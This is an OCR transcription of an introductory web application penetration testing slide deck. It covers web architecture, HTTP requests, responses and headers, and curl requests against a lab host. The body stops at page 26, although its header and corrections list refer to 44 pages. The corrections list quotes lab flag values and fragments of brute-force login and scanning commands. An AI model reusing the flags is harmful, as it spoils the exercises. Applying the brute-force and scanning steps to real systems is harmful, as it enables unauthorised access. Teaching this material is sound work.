# Module 5 Content: Introduction to the Web and HTTP Protocol

Filtered page-by-page transcription of the source slide deck.

| Field | Value |
|---|---|
| Source | originals/module5.pdf |
| Title | 05-Web Application Penetration Testing: Introduction to the Web and HTTP Protocol |
| Pages | 44 |
| Embedded screenshots | 94 |
| Producer | Skia/PDF m152 (HeadlessChrome/152), letter |
| Text layer | Page numbers and deck footer only |
| Method | pdfimages -png -p, four-pass tesseract, best score wins |
| Format | One `## PAGE n` section per page, one `**[n]**` block per slide |

## Omitted (not learning content)

- Deck footer on every page: "05-Web Application Penetration Testing: Introduction to the Web and HTTP Protocol" plus the page number.
- INE branding marks, the "INE" logo, and the small orange triangle bullet glyphs.
- Browser chrome: tab strip, address bar, bookmark toolbar text, back and forward buttons.
- Burp Suite and Firefox panel furniture: the Raw/Headers/Hex/Render tab labels, the Request/Response split labels, and the scrollbar artefacts.
- Half-typed keystrokes and repeated command lines that appear twice because the presenter typed and then re-ran.
- Duplicate slide titles where the same heading continues across two pages. The heading is kept once and the continuation is noted.

## Corrections / reconstruction (page by page)

1. p1: the OCR mangled the topic list into "H H of P Protocol Fundamentals P Requests & Responses PS". The real list is seven topics, read from the render.
2. p1: "Oo" and "e" bullet artefacts removed throughout. They are OCR readings of the orange bullet glyph.
3. p2: "e This Client-Server Architecture" is a bullet plus the word "Client-Server". Reconstructed.
4. p5: "ltinvolves" is "It involves". "VWAF" is "WAF". Reconstructed.
5. p6: "ltis asimulated" is "It is a simulated". Reconstructed.
6. p7: "pentestina" is "pentesting". Reconstructed.
7. p9: "|Itis acombination" is "It is a combination". Reconstructed.
8. p9: the threats table splits across p9 and p10. The row order is preserved and the split is noted.
9. p10: "Using Components with Known Vulnerabilities | Integrating" has a stray pipe from the table border. Removed.
10. p10: "Inadequate Access Controls" and "Broken Access Control" have the same description on the slide. Reproduced as displayed, not merged.
11. p12: "HIML" is "HTML". "HT TP" is "HTTP". Reconstructed.
12. p12: "Apache2, Nginx, Microsoft IIS etc" read from the render.
13. p13: "HI TP" and "HIT TP" are "HTTP". Reconstructed.
14. p14: "JSON UavaScript Object Notation" is "JSON (JavaScript Object Notation)". Reconstructed.
15. p16: the architecture diagram is a picture with embedded labels. The labels are transcribed as a text diagram, not as prose.
16. p17: two diagrams on one page. The five-step render flow and the browser parser flow are separated.
17. p18: "HTTPhas 2 versions" is "HTTP has 2 versions". "URI's" is "URIs". Reconstructed.
18. p18: the `\r\n` block is a diagram, not a command. Transcribed as a text block.
19. p19: "URL (Uniform Resource Locator)" is correct on the slide even though the request line field is technically a path. Reproduced as displayed.
20. p20: the request example is inside a screenshot of a browser and a server. Only the request text is kept.
21. p20: "WoWw64" is "WOW64". "Gecko/20100101 Firefox/36.0" is correct.
22. p21: "wowe4;" is a stray OCR artefact from the HOST HEADER label. Removed.
23. p21: "WOW6e4" is "WOW64". Reconstructed.
24. p22: "Response Body (Optional" is missing the closing bracket on the slide. Reproduced as displayed.
25. p23: "HTTP/1.1 200 OK" and the header block read from the render.
26. p24: the `max-age=<SECONDS>` row is correct. The angle brackets are part of the directive syntax.
27. p25: `X-Powered-By: PHP/5.5.9-lubuntu4.25` in OCR is `PHP/5.5.9-1ubuntu4.25`. Read from the render.
28. p25: `GET /IHTTP/1.1` in OCR is `GET / HTTP/1.1`. The `I` is a cursor artefact.
29. p25: the `*` and `>` lines in the OCR are curl verbose markers. Only the meaningful ones are kept.
30. p26: `ae WawelemmGE |, HEAD, OPTIONS` in OCR is `Allow: GET,HEAD,OPTIONS`. Read from the render.
31. p27: `Host aniketpandey.tech:8@ was resolved` is `Host aniketpandey.tech:80 was resolved`. The `@` is a cursor.
32. p27: `HTTP/1.@ 308` is `HTTP/1.0 308`. `Refresh: Q;url=` is `Refresh: 0;url=`.
33. p28: `application/x-ww-form-urlencoded` is `application/x-www-form-urlencoded`. Reconstructed.
34. p28: `192.173.83.3` read from the render.
35. p29: `demo.ine. local` has a stray space. Corrected to `demo.ine.local`.
36. p29: `DELETH` is `DELETE`. `applLication` is `application`. `Keep-alive` is `keep-alive`.
37. p30: `Allow: OPTIONS, GET, HEAD, POST, DELETE, TRACE, PROPFIND, PROPPATCH, COPY , MOV E, LOCK, UNLOCK` is one wrapped line. Joined.
38. p31: `TETF` is `IETF`. `lubuntu` is `1ubuntu`. Reconstructed.
39. p34: `wordLlists` is `wordlists`. `http: //target.ine. local` is `http://target.ine.local`.
40. p35: `FLAG2_05b4fa9d2ble49e2bcebf4c6aaef6a92` in OCR is `FLAG2_05b4fa9d2b1e49e2bcebf4c6aaef6a92`. Read from the render.
41. p35: `FLAG] 556aa9542f7d436498429d6el1fa6a230` in OCR is `FLAG1_556aa9542f7d436498429d6e1fa6a230`. Read from the render.
42. p35: `"/lLogin:username=` is `"/login:username=`. `USER*` and `PASS*` are `^USER^` and `^PASS^`.
43. p36: `FLAG3_b19f2a2669e9462db4a0678a6cC955301` in OCR is `FLAG3_b19f2a2669e9462db4a0678a6c955301`. Read from the render.
44. p37: `FLAG4 f370893e50bc4ef0ad9d574737e4d4c7` is `FLAG4_f370893e50bc4ef0ad9d574737e4d4c7`. The underscore was lost in OCR.
45. p38: `wd` and `it` at the end of the bullet list are OCR artefacts from the slide graphic. Removed.
46. p39: the `+ + + 4+ + + + + + <4` line is a row of bullet glyphs. Removed.
47. p40: `iIN&` and `a` are logo and bullet artefacts. Removed.
48. p41: `o 6ldentify` is "Identify". `Jest` is "Test". `fixatio ye` is "fixation". Reconstructed.
49. p42: `VVordPress` is "WordPress". `Its` is "its". Reconstructed.
50. p44: `sudo nmap -Pn -sS -sV -1f4 qemo.ine. local` in OCR is `sudo nmap -Pn -sS -sV -T4 demo.ine.local`. Read from the render.
51. p44: `Apache httpd 2.4.18 ((Ubuntu) )` is `Apache httpd 2.4.18 ((Ubuntu))`.
52. p44: the second wpscan line ends with `s3-spidering-wordlist.txt`, which looks like a second wordlist argument. Reproduced as displayed and flagged.

## PAGE 1

**[1]** Course Topic Overview

- Introduction To Web Application Security Testing
- Common Web Application Threats
- Web Application Architecture
- Web Application Technologies
- HTTP Protocol Fundamentals
- HTTP Requests & Responses
- HTTPS

**[2]** What Are Web Applications?

Web applications are software programs that run on web servers and are accessible over the internet through web browsers.

They are designed to provide interactive and dynamic functionality to users, allowing them to perform various tasks, access information, and interact with data online.

Web applications have become an integral part of modern internet usage, and they power a wide range of online services and activities. Examples of web applications include:

- Social media platforms (e.g., Facebook, Twitter)
- Online email services (e.g., Gmail, Outlook)
- E-commerce websites (e.g., Amazon, eBay)
- Cloud-based productivity tools (e.g., Google Workspace, Microsoft Office 365)

## PAGE 2

**[3]** How Do Web Applications Work?

- Client-Server Architecture: Web applications follow the client-server model, where the application's logic and data are hosted on a web server, and users access it using web browsers on their devices.
- User Interface (UI): The user interface of web applications is usually presented through a combination of HTML (Hypertext Markup Language), CSS (Cascading Style Sheets), and JavaScript to create dynamic and interactive interfaces.
- Internet Connectivity: Web applications require an internet connection for users to access them. Users interact with the application by sending requests to the server, which processes those requests and sends back the appropriate responses.

**[4]** How Do Web Applications Work? (continued)

- Cross-Platform Compatibility: Web applications are accessible from different devices and operating systems without requiring installation or specific software, making them platform-independent.
- Statelessness: HTTP, the protocol used for communication between web browsers and servers, is stateless. Web applications must manage user sessions and state to remember user interactions and ensure continuity.

## PAGE 3

**[5]** Web Application Security

- Web application security is a critical aspect of cybersecurity that focuses on protecting web applications from various security threats and vulnerabilities, and attacks.
- The primary objective of web application security is to ensure the confidentiality, integrity, and availability of data processed by web applications while mitigating the risk of unauthorized access, data breaches, and service disruptions.
- Web applications are attractive targets for attackers due to their public accessibility and the potential for gaining access to sensitive data, such as personal information, financial data, or intellectual property.

**[6]** The Importance Of Web App Security

Web application security is of paramount importance in today's digital landscape due to the increasing reliance on web applications for various purposes. Here are some key reasons why web application security is crucial:

- Protection of Sensitive Data: Web applications often handle sensitive user data such as personal information, financial details, and login credentials. A security breach in a web application can lead to unauthorized access and exposure of this sensitive data, leading to severe privacy and compliance issues.
- Safeguarding User Trust: Users expect that the web applications they interact with are secure and will protect their information. A security incident can erode user trust, resulting in a loss of customers, reputation damage, and negative publicity.

## PAGE 4

**[7]** The Importance Of Web App Security (continued)

- Protection Against DDoS Attacks: Web applications are often targeted by Distributed Denial of Service (DDoS) attacks, which aim to overwhelm the application's infrastructure and make it unavailable to legitimate users.
- Maintaining Business Continuity: Web applications are critical for business operations, and any disruption to their availability can lead to downtime and productivity loss. Robust security measures help maintain business continuity and prevent costly disruptions.
- Preventing Defacement and Data Manipulation: Web application vulnerabilities can be exploited to deface web pages, alter content, or inject malicious code, damaging the organization's brand and credibility.

**[8]** Web Application Security Practices

- Authentication and Authorization: Implementing robust authentication mechanisms to verify the identity of users and authorization controls to grant appropriate access privileges based on user roles.
- Input Validation: Ensuring that all data inputs from users are validated to prevent common attacks like SQL injection and cross-site scripting (XSS).
- Secure Communication: Using encryption protocols like HTTPS (TLS/SSL) to secure the communication between the user's browser and the web server, protecting sensitive data in transit.
- Secure Coding Practices: Adhering to secure coding standards and practices to minimize the introduction of vulnerabilities during the development phase.

## PAGE 5

**[9]** Web Application Security Practices (continued)

- Regular Security Updates: Keeping the web application and its underlying software libraries up to date with the latest security patches and updates.
- Least Privilege Principle: Assigning the minimum necessary privileges to users, processes, and systems to reduce the potential impact of a security breach.
- Web Application Firewalls (WAF): Implementing a WAF to filter and monitor HTTP requests, blocking malicious traffic and protecting against known attack patterns.
- Session Management: Implementing secure session handling to prevent session hijacking and ensure the user's identity is maintained securely throughout the session.

**[10]** Web Application Security Testing

- Web application security testing is the process of evaluating and assessing the security aspects of web applications to identify vulnerabilities, weaknesses, and potential security risks.
- It involves conducting various tests and assessments to ensure that web applications are resistant to security threats and can effectively protect sensitive data and functionalities from unauthorized access or malicious activities.
- The primary goal of web application security testing is to uncover security flaws before they are exploited by attackers.
- By identifying and addressing vulnerabilities, organizations can enhance the overall security posture of their web applications, reduce the risk of data breaches and unauthorized access, and protect their users and sensitive information.

## PAGE 6

**[11]** Web Application Security Testing Types

- Authentication and Authorization Testing: Evaluating the effectiveness of authentication mechanisms and access control features to ensure that only authorized users have appropriate access levels.
- Input Validation and Output Encoding Testing: Assessing how the application handles user inputs to prevent common security vulnerabilities like XSS and SQL injection.
- Session Management Testing: Verifying how the application manages user sessions and related tokens to prevent session-related attacks.
- API Security Testing: Assessing the security of APIs (Application Programming Interfaces) used by the web application for data exchange and integration with other systems.

**[12]** Web Application Penetration Testing

- Web application pentesting is a subset of web application security testing that specifically involves attempting to exploit identified vulnerabilities.
- It is a simulated attack on the web application conducted by skilled security professionals known as pentesters, bug bounty hunters or ethical hackers.
- The process involves a systematic and controlled approach to assess the application's security by attempting to exploit known vulnerabilities.

## PAGE 7

**[13]** Web App Pentesting vs Web App Security Testing

Key differences between web app security testing and web app pentesting:

- Scope: Web application security testing covers a broader range of assessments, including static and dynamic analysis, while web application pentesting focuses on actively exploiting vulnerabilities.
- Objective: The primary goal of security testing is to identify weaknesses, whereas pentesting aims to validate vulnerabilities and assess the organization's ability to detect and respond to attacks.
- Methodology: Security testing includes both manual and automated techniques, while pentesting is predominantly a manual process, involving the use of various tools and techniques for exploitation.
- Exploitation: Security testing does not involve exploitation of vulnerabilities, while pentesting does, albeit in a controlled and authorized manner.

**[14]** Web App Pentesting vs Web App Security Testing (table)

| Aspect | Web App Security Testing | Web App Pentesting |
|---|---|---|
| Objective | Identify vulnerabilities and weaknesses without actively exploiting them | Actively attempt to exploit identified vulnerabilities and assess the organization's response |
| Focus | Broader in scope, includes both manual and automated testing techniques | Specific to identifying vulnerabilities and exploiting them, mainly manual |
| Methodology | Various types of assessments, such as SAST, DAST, IAST, SCA, etc. | Manual testing using tools and techniques to simulate real-world attacks |
| Exploitation | Does not involve exploitation of vulnerabilities | Involves controlled exploitation to validate vulnerabilities |
| Impact | Non-intrusive; primarily focused on identifying issues | Can be intrusive, may cause application disruption during testing |
| Reporting | Identifies vulnerabilities and provides remediation recommendations | Documents successful exploits, identifies weaknesses, and recommends remediation measures |
| Testing Approach | May include automation for vulnerability scanning | Primarily manual, using manual testing techniques and tools |
| Goal | Enhance overall security posture of the web application | Validate the effectiveness of existing security controls and incident response capabilities |

## PAGE 8

**[15]** Common Web Application Threats & Risks

- Given the increased adoption of web applications, it comes as no surprise that web apps are constantly exposed to various security threats and risks due to their widespread accessibility and the valuable data they process.
- Understanding these common security threats is crucial for developers, security professionals, and organizations to implement effective measures and safeguard their web applications.
- The actual impact and severity of each threat may vary depending on the specific web application and its security measures.
- Web application security requires a proactive and comprehensive approach to mitigate these threats and protect sensitive data and user interactions effectively.

**[16]** Threat vs Risk

Threat:

- A threat refers to any potential source of harm or adverse event that may exploit a vulnerability in a system or organization's security measures.
- Threats can be human-made, such as cybercriminals, hackers, or insiders with malicious intent, or they can be natural, such as floods, earthquakes, or power outages.
- In the context of cybersecurity, threats can include various types of attacks, like malware infections, phishing attempts, denial-of-service attacks, and data breaches.

## PAGE 9

**[17]** Threat vs Risk (continued)

Risk:

- Risk is the potential for a loss or harm resulting from a threat exploiting a vulnerability in a system or organization.
- It is a combination of the likelihood or probability of a threat occurrence and the impact or severity of the resulting adverse event.
- Risk is often measured in terms of the likelihood of an incident happening and the potential magnitude of its impact.

In summary, a threat is a potential danger or harmful event, while risk is the probability and potential impact of that event happening.

Threats can exist, but they may or may not pose a significant risk depending on the vulnerabilities and security measures in place to mitigate them.

**[18]** Common Web Application Threats & Risks (table, part 1)

| Threat/Risk | Description |
|---|---|
| Cross-Site Scripting (XSS) | Attackers inject malicious scripts into web pages viewed by other users, leading to unauthorized access to user data, session hijacking, and browser manipulation |
| SQL Injection (SQLi) | Attackers manipulate user input to inject malicious SQL code into the application's database, leading to unauthorized data access, data manipulation, or database compromise |
| Cross-Site Request Forgery (CSRF) | Attackers trick authenticated users into unknowingly performing actions on a web application, such as changing account details, by exploiting their active sessions |
| Security Misconfigurations | Improperly configured servers, databases, or application frameworks can expose sensitive data or provide entry points for attackers |
| Sensitive Data Exposure | Failure to adequately protect sensitive data, such as passwords or personal information, can lead to data breaches and identity theft |
| Brute-Force and Credential Stuffing | Attackers use automated tools to guess usernames and passwords, attempting to gain unauthorized access to user accounts |
| File Upload Vulnerabilities | Insecure file upload mechanisms can enable attackers to upload malicious files, leading to remote code execution or unauthorized access to the server |

## PAGE 10

**[19]** Common Web Application Threats & Risks (table, part 2)

| Threat/Risk | Description |
|---|---|
| Denial-of-Service (DoS) and Distributed DoS (DDoS) | DoS and DDoS attacks aim to overwhelm web application servers, causing service disruptions and denying legitimate users access |
| Server-Side Request Forgery (SSRF) | Attackers use SSRF to make requests from the server to internal resources or external networks, potentially leading to data theft or unauthorized access |
| Inadequate Access Controls | Weak access controls may allow unauthorized users to access restricted functionalities or sensitive data |
| Using Components with Known Vulnerabilities | Integrating third-party components with known security flaws can introduce weaknesses into the web application |
| Broken Access Control | Inadequate access controls can allow unauthorized users to access restricted functionalities or sensitive data |

Note: the slide gives the same description for "Inadequate Access Controls" and "Broken Access Control". Reproduced as displayed.

**[20]** Web Application Architecture

- Web application architecture refers to the structure and organization of components and technologies used to build a web application.
- It defines how different parts of the application interact with each other to deliver its functionality, handle user requests, and manage data.
- A well-designed web application architecture is crucial for ensuring scalability, maintainability, and security.
- Before performing a security assessment on a web application, it is vitally important to know how web applications work with regards to the underlying architecture. This knowledge will provide you with a much better understanding of where and how to identify and exploit potential vulnerabilities or misconfigurations in web applications.

## PAGE 11

**[21]** Web Application Components (table)

| Component | Function |
|---|---|
| User Interface (UI) | The visual presentation of the web application seen and interacted with by users. Includes web pages, forms, menus, buttons, and other interactive components |
| Client-Side Technologies | HTML, CSS, and JavaScript, used to create the user interface and handle interactions directly within the user's web browser |
| Server-Side Technologies | Programming languages (e.g., PHP, Python, Java, Ruby) and frameworks, used to implement business logic, process requests, access databases, and generate dynamic content |
| Databases | Used to store and manage the web application's data. They store user information, content, configurations, and other relevant data |
| Application Logic | The rules and procedures that govern how the web application functions. Includes user authentication, data validation, security checks, and other business rules |
| Web Servers | Handle the initial request from clients and serve the client-side components, such as static files (HTML, CSS, JavaScript), to the users |
| Application Servers | Execute the server-side code and handle the dynamic processing of client requests. They communicate with databases, perform business logic, and generate dynamic content |

**[22]** Client-side Processing

- Client-side processing involves executing tasks and computations on the user's device, typically within their web browser.
- The client-side refers to the user's end of the web application, where the web browser and user interface reside.
- Client-side processing has some limitations. It is not suitable for handling sensitive or critical operations, as it can be easily manipulated by users or malicious actors.

## PAGE 12

**[23]** Client-Side Technologies

- HTML (Hypertext Markup Language) - HTML is the markup language used to structure and define the content of web pages. It provides the foundation for creating the layout and structure of the UI.
- CSS (Cascading Style Sheets) - CSS is used to define the presentation and styling of web pages. It allows developers to control the colors, fonts, layout, and other visual aspects of the UI.
- JavaScript - JavaScript is a scripting language that enables interactivity in web applications. It is used to create dynamic and responsive UI elements, handle user interactions, and perform client-side validations.
- Cookies and Local Storage - Cookies and local storage are client-side mechanisms to store small amounts of data on the user's browser. They are often used for session management and remembering user preferences.

**[24]** Server-Side Technologies

- Web Server - The web server is responsible for receiving and responding to HTTP requests from clients (web browsers). It hosts the web application's files, processes requests, and sends responses back to clients. (Apache2, Nginx, Microsoft IIS etc)
- Application Server - The application server runs the business logic of the web application. It processes user requests, accesses databases, and performs computations to generate dynamic content that the web server can serve to clients.
- Database Server - The database server stores and manages the web application's data. It stores user information, content, configurations, and other relevant data required for the application's operation. (MySQL, PostgreSQL, MSSQL, Oracle etc)

## PAGE 13

**[25]** Server-Side Technologies (continued)

- Server-side Scripting Languages - Server-side scripting languages (e.g., PHP, Python, Java, Ruby) are used to handle server-side processing. They interact with databases, perform validations, and generate dynamic content before sending it to the client.

**[26]** Communication & Data Flow

- Web applications communicate over the internet using HTTP (Hypertext Transfer Protocol).
- When a user interacts with the web application by clicking on links or submitting forms, the client sends HTTP requests to the server.
- The server processes these requests, interacts with the database if necessary, performs the required actions, and generates an HTTP response.
- The response is then sent back to the client, which renders the content and presents it to the user.

**[27]** Data Interchange

- Data interchange refers to the process of exchanging data between different computer systems or applications, allowing them to communicate and share information.
- It is a fundamental aspect of modern computing, enabling interoperability and data sharing between diverse systems, platforms, and technologies.
- Data interchange involves the conversion of data from one format to another, making it compatible with the receiving system.
- This ensures that data can be interpreted and utilized correctly by the recipient, regardless of the differences in their data structures, programming languages, or operating systems.

## PAGE 14

**[28]** Data Interchange Technologies

- APIs (Application Programming Interfaces) - APIs allow different software systems to interact and exchange data. Web applications use APIs to integrate with external services, share data, and provide functionalities to other applications.

**[29]** Data Interchange Protocols

- JSON (JavaScript Object Notation) - JSON is a lightweight and widely used data interchange format that is easy for both humans and machines to read and write. It is based on JavaScript syntax and primarily used for transmitting data between a server and a web application as an alternative to XML.
- XML (eXtensible Markup Language) - XML is a versatile data interchange format that uses tags to define the structure of the data. It allows users to create their custom tags and define complex hierarchical data structures. XML is commonly used for configuration files, web services, and data exchange between different systems.

## PAGE 15

**[30]** Data Interchange Protocols (continued)

- REST (Representational State Transfer) - REST is a software architectural style that uses standard HTTP methods (GET, POST, PUT, DELETE) for data interchange. It is widely used for creating web APIs that allow applications to interact and exchange data over the internet.
- SOAP (Simple Object Access Protocol) - SOAP is a protocol for exchanging structured information in the implementation of web services. It uses XML as the data interchange format and provides a standardized method for communication between different systems.

**[31]** Security Technologies

- Authentication and Authorization Mechanisms - Authentication verifies the identity of users, while authorization controls access to different parts of the web application based on user roles and permissions.
- Encryption (SSL/TLS) - SSL (Secure Socket Layer) or TLS (Transport Layer Security) is used to encrypt data transmitted between the client and server, ensuring secure communication and data protection.

## PAGE 16

**[32]** External Technologies

- Content Delivery Networks (CDNs) - CDNs are used to distribute static content (e.g., images, CSS files, JavaScript libraries) to multiple servers located worldwide, improving the web application's performance and reliability.
- Third-Party Libraries and Frameworks - Web applications often leverage third-party libraries and frameworks to speed up development and access advanced features.

**[33]** Web Application Architecture (diagram)

```text
   Users / Clients                    Web Server
   (browser)                          (web app logic)
        |                                  |
        |  1. makes request                |  contains
        |     via HTTP/HTTPS  -----------> |  PHP, JS, Python,
        |                                  |  Java
        |  2. receives                     |
        |     response/results <---------- |
        |     via HTTP/HTTPS               |
        |                                  |
        +---- Frontend --------------------+---- Database
              HTML, CSS, JS                    stores data
```

The slide draws the client on the left, the web server in the middle, and the database on the right. The frontend (HTML, CSS, JS) is what users see and interact with. The web server holds the application logic. The database stores the data.

## PAGE 17

**[34]** How Web Pages Are Rendered (diagram)

```text
   1. User visits a web address and
      requests a resource from the server
                    |
                    v
   2. Server provides the HTML file
      with JS
                    |
                    v
   3. JS is downloaded to the browser
                    |
                    v
   4. JS is executed by the browser
      and used to render web pages
                    |
                    v
   5. Browser renders the web page
      for the client
```

**[35]** How Web Browsers Parse Responses (diagram)

```text
        Webpage HTML
             |
             v
      +--------------+        +------------------+
      | HTML Parser  |        |  CSS Parser      |
      +--------------+        +------------------+
             |                        |
             v                        v
      +--------------+        +------------------+
      |     DOM      |        |   Style rules    |
      +--------------+        +------------------+
             |                        |
             +-----------+------------+
                         |
                         v
                +------------------+
                | JavaScript Engine|
                | run code to      |
                | modify the page  |
                +------------------+
```

The slide shows the HTML parser building the DOM, the CSS parser building style rules, and the JavaScript engine running code that modifies the page.

## PAGE 18

**[36]** HTTP Protocol

- HTTP (Hypertext Transfer Protocol) is a stateless application layer protocol used for the transmission of resources like web application data and runs on top of TCP.
- It was specifically designed for communication between web browsers and web servers.
- HTTP utilizes the typical client-server architecture for communication, whereby the browser is the client, and the web server is the server.
- Resources are uniquely identified with a URL/URI.
- HTTP has 2 versions: HTTP 1.0 and HTTP 1.1.
  - HTTP 1.1 is the most widely used version of HTTP and has several advantages over HTTP 1.0 such as the ability to re-use the same connection and can request for multiple URIs/Resources.

**[37]** HTTP Protocol Basics

- During HTTP communication, the client and the server exchange messages, typically classified as HTTP requests and responses.
- The client sends requests to the server and gets back responses.

```text
   REQUEST LINE\r\n
   HEADERS\r\n
   \r\n
   MESSAGE BODY\r\n
```

- `\r` (Carriage Return): moves the cursor to the beginning of the line
- `\n` (Line Feed): moves the cursor down to the next line
- `\r\n`: is the same as hitting the enter key on your keyboard

## PAGE 19

**[38]** HTTP Request Components: Request Line

The request line is the first line of an HTTP request and contains the following three components:

- HTTP method (e.g., GET, POST, PUT, DELETE, etc.): Indicates the type of request being made.
- URL (Uniform Resource Locator): The address of the resource the client wants to access.
- HTTP version: The version of the HTTP protocol being used (e.g., HTTP/1.1).

**[39]** HTTP Request Components: Request Headers

Headers provide additional information about the request. Common headers include:

- User-Agent: Information about the client making the request (e.g., browser type).
- Host: The hostname of the server.
- Accept: The media types the client can handle in the response (e.g., HTML, JSON).
- Authorization: Credentials for authentication, if required.
- Cookie: Information stored on the client-side and sent back to the server with each request.

**[40]** Request Body (Optional)

Some HTTP methods (like POST or PUT) include a request body where data is sent to the server, typically in JSON or form data format.

## PAGE 20

**[41]** HTTP Request Example

Let us examine an HTTP request in detail. The following is the data contained in a request that we send when we navigate to www.google.com with a web browser.

```text
GET / HTTP/1.1
Host: www.google.com
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64; rv:36.0)
 Gecko/20100101 Firefox/36.0
Accept: text/html,application/xhtml+xml
Accept-Encoding: gzip, deflate
Connection: keep-alive
```

**[42]** HTTP Request Methods Explained (table)

| Method | Function |
|---|---|
| GET | Retrieve data from the server. Requests the resource in the URL and does not modify the server's state. Safe and idempotent |
| POST | Submit data to be processed by the server. Typically includes data in the request body. Can change server state and is not idempotent |
| PUT | Update or create a resource at the specified URL. Replaces the entire resource with the new representation in the request body |
| DELETE | Remove the resource specified by the URL from the server. After success the resource is no longer available at that URL |
| PATCH | Apply partial modifications to a resource. Similar to PUT but only updates specific parts rather than replacing the whole resource |
| HEAD | Similar to GET but only retrieves the response headers and not the response body. Used to check resource existence or modification dates |
| OPTIONS | Retrieve information about the communication options available for the target resource. Shows supported methods and headers |

## PAGE 21

**[43]** HTTP Request Host Header

This is the beginning of HTTP Request Headers. HTTP Headers have the following structure: `Header-name: Header-Value`.

The Host header allows a web server to host multiple websites at a single IP address. Our browser is specifying in the Host header which website you are interested in.

```text
GET / HTTP/1.1
Host: www.google.com
User-Agent: Mozilla/5.0 (Windows NT 6.1;
 rv:36.0) Gecko/20100101 Firefox/36.0
Accept: text/html, application/xhtml+xml
Accept-Encoding: gzip, deflate
Connection: keep-alive
```

**[44]** HTTP Request Accept-Encoding Header

- The Accept-Encoding header is similar to Accept, and is used to restrict the content encoding that is acceptable in the response.
- Content encoding is primarily used to allow a document to be compressed or transformed without losing the original format and without the loss of information.

```text
GET / HTTP/1.1
Host: www.google.com
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64;
 rv:36.0) Gecko/20100101 Firefox/36.0
Accept: text/html, application/xhtml+xml
Accept-Encoding: gzip, deflate
Connection: keep-alive
```

## PAGE 22

**[45]** HTTP Request Connection Header

- When using HTTP 1.1, you can maintain/re-use the connection to the remote web server for an unspecified amount of time using the value "keep-alive".
- This indicates that all requests to the web server will continue to be sent through this connection without initiating a new connection every time (as in HTTP 1.0).

```text
GET / HTTP/1.1
Host: www.google.com
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64;
 rv:36.0) Gecko/20100101 Firefox/36.0
Accept: text/html, application/xhtml+xml
Accept-Encoding: gzip, deflate
Connection: keep-alive
```

**[46]** HTTP Response Components: Response Headers

Similar to request headers, response headers provide additional information about the response. Common headers include:

- Content-Type: The media type of the response content (e.g., text/html, application/json).
- Content-Length: The size of the response body in bytes.
- Set-Cookie: Used to set cookies on the client-side for subsequent requests.
- Cache-Control: Directives for caching behavior.

**[47]** Response Body (Optional)

The response body contains the actual content of the response. For example, in the case of an HTML page, the response body will contain the HTML markup.

## PAGE 23

**[48]** HTTP Response Example

The code snippet below is an example of a typical web server response. Note: the body of the response/page content has been omitted as it is not relevant at this point in time.

Let us inspect some of these HTTP response headers in greater detail.

```text
HTTP/1.1 200 OK
Date: Fri, 13 Mar 2015 11:26:05 GMT
Cache-Control: private, max-age=0
Content-Type: text/html; charset=UTF-8
Content-Encoding: gzip
Server: gws
Content-Length: 258

<PAGE CONTENT>
```

**[49]** HTTP Response Cache-Control Header

- The Cache headers allow the Browser and the Server to agree about caching rules. It allows web servers to instruct clients on how long they can cache the response and under what conditions they should revalidate it with the server.
- This helps in optimizing the performance and efficiency of web applications by reducing unnecessary network requests.

```text
HTTP/1.1 200 OK
Date: Fri, 13 Mar 2015 11:26:05 GMT
Cache-Control: private, max-age=0
Content-Type: text/html; charset=UTF-8
Content-Encoding: gzip
Server: gws
Content-Length: 258

<PAGE CONTENT>
```

## PAGE 24

**[50]** Cache-Control Directives (table)

| Directive | Meaning |
|---|---|
| Public | Indicates that the response can be cached by any intermediary caches (such as proxy servers) and shared across different users |
| Private | Specifies that the response is intended for a specific user and should not be cached by intermediate caches |
| no-cache | Instructs the client to revalidate the response with the server before using the cached version. It does not prevent caching but requires revalidation |
| no-store | Directs the client and intermediate caches not to store any version of the response. It ensures that the response is not cached in any form |
| max-age=<SECONDS> | Specifies the maximum amount of time in seconds that the response can be cached by the client. After this period, the client should revalidate with the server |

**[51]** HTTP Response Server Header

- The Server header displays the Web Server banner, for example, Apache, Nginx, IIS etc.
- Google uses a custom web server banner: gws (Google Web Server).

```text
HTTP/1.1 200 OK
Date: Fri, 13 Mar 2015 11:26:05 GMT
Cache-Control: private, max-age=0
Content-Type: text/html; charset=UTF-8
Content-Encoding: gzip
Server: gws
Content-Length: 258

<PAGE CONTENT>
```

## PAGE 25

**[52]** curl -v GET request

```text
root@attackdefense:~# curl -v http://192.191.151.3/
Trying 192.191.151.3:80...
TCP_NODELAY set
Connected to 192.191.151.3 (192.191.151.3) port 80 (#0)
GET / HTTP/1.1
Host: 192.191.151.3
User-Agent: curl/7.67.0
Accept: */*

> 
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 200 OK
< Date: Tue, 25 Jul 2023 22:51:47 GMT
< Server: Apache
< X-Powered-By: PHP/5.5.9-1ubuntu4.25
< Set-Cookie: PHPSESSID=4kdjee8snv5s820pemr41p6973; path=/
< Expires: Thu, 19 Nov 1981 08:52:00 GMT
< Cache-Control: no-store, no-cache, must-revalidate,
 post-check=0, pre-check=0
< Pragma: no-cache
< Vary: Accept-Encoding
< Content-Length: 4408
< Content-Type: text/html
```

**[53]** curl -I HEAD request

```text
root@attackdefense:~# curl -I http://192.191.151.3/
HTTP/1.1 200 OK
Date: Tue, 25 Jul 2023 22:56:22 GMT
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
Set-Cookie: PHPSESSID=v0ml1759oui3n8aagn63ladba4; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate,
 post-check=0, pre-check=0
Pragma: no-cache
Content-Type: text/html
```

## PAGE 26

**[54]** curl -v -X OPTIONS request

```text
root@attackdefense:~# curl -v -X OPTIONS http://192.191.151.3/
Trying 192.191.151.3:80...
TCP_NODELAY set
Connected to 192.191.151.3 (192.191.151.3) port 80 (#0)
OPTIONS / HTTP/1.1
Host: 192.191.151.3
User-Agent: curl/7.67.0
Accept: */*

> 
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 200 OK
< Date: Tue, 25 Jul 2023 22:57:46 GMT
< Server: Apache
< X-Powered-By: PHP/5.5.9-1ubuntu4.25
< Set-Cookie: PHPSESSID=e06ddc7i6bouihedprfh915n62; path=/
< Expires: Thu, 19 Nov 1981 08:52:00 GMT
< Cache-Control: no-store, no-cache, must-revalidate,
 post-check=0, pre-check=0
< Pragma: no-cache
< Allow: GET,HEAD,OPTIONS
< Content-Length: 0
